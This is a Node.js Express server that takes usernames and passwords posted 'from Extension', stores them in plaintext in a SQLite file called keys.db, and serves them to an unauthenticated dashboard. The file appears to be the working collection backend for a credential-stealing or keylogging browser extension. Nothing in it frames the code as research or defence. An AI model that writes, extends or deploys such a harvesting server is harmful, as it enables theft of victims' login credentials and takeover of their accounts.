const express = require('express');
const Database = require('better-sqlite3');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

// 1. Setup Database (SQLite - File based, no SQL server needed)
const dbPath = path.join(__dirname, 'keys.db');
const db = new Database(dbPath);

// Create table if not exists
db.exec(`
  CREATE TABLE IF NOT EXISTS logs (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT,
    password TEXT,
    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
  )
`);

app.use(express.json());
app.use(express.static('public')); // Serve the HTML dashboard

// 2. API: Receive Data from Extension
app.post('/api/log', (req, res) => {
  const { username, password } = req.body;
  
  if (!username && !password) {
    return res.status(400).send('No data received');
  }

  const stmt = db.prepare('INSERT INTO logs (username, password) VALUES (?, ?)');
  stmt.run(username || '', password || '');
  
  res.json({ status: 'ok' });
});

// 3. API: Get All Logs (for the dashboard)
app.get('/api/logs', (req, res) => {
  const { sort, order, dateFrom, dateTo } = req.query;
  
  let query = 'SELECT * FROM logs WHERE 1=1';
  const params = [];

  // Date Filtering
  if (dateFrom) {
    query += ` AND timestamp >= ?`;
    params.push(dateFrom);
  }
  if (dateTo) {
    query += ` AND timestamp <= ?`;
    params.push(dateTo);
  }

  // Sorting
  if (sort) {
    const validSorts = ['id', 'username', 'password', 'timestamp'];
    if (validSorts.includes(sort)) {
      query += ` ORDER BY ${sort} ${order === 'desc' ? 'DESC' : 'ASC'}`;
    } else {
      query += ' ORDER BY id DESC';
    }
  } else {
    query += ' ORDER BY id DESC';
  }

  const rows = db.prepare(query).all(...params);
  res.json(rows);
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
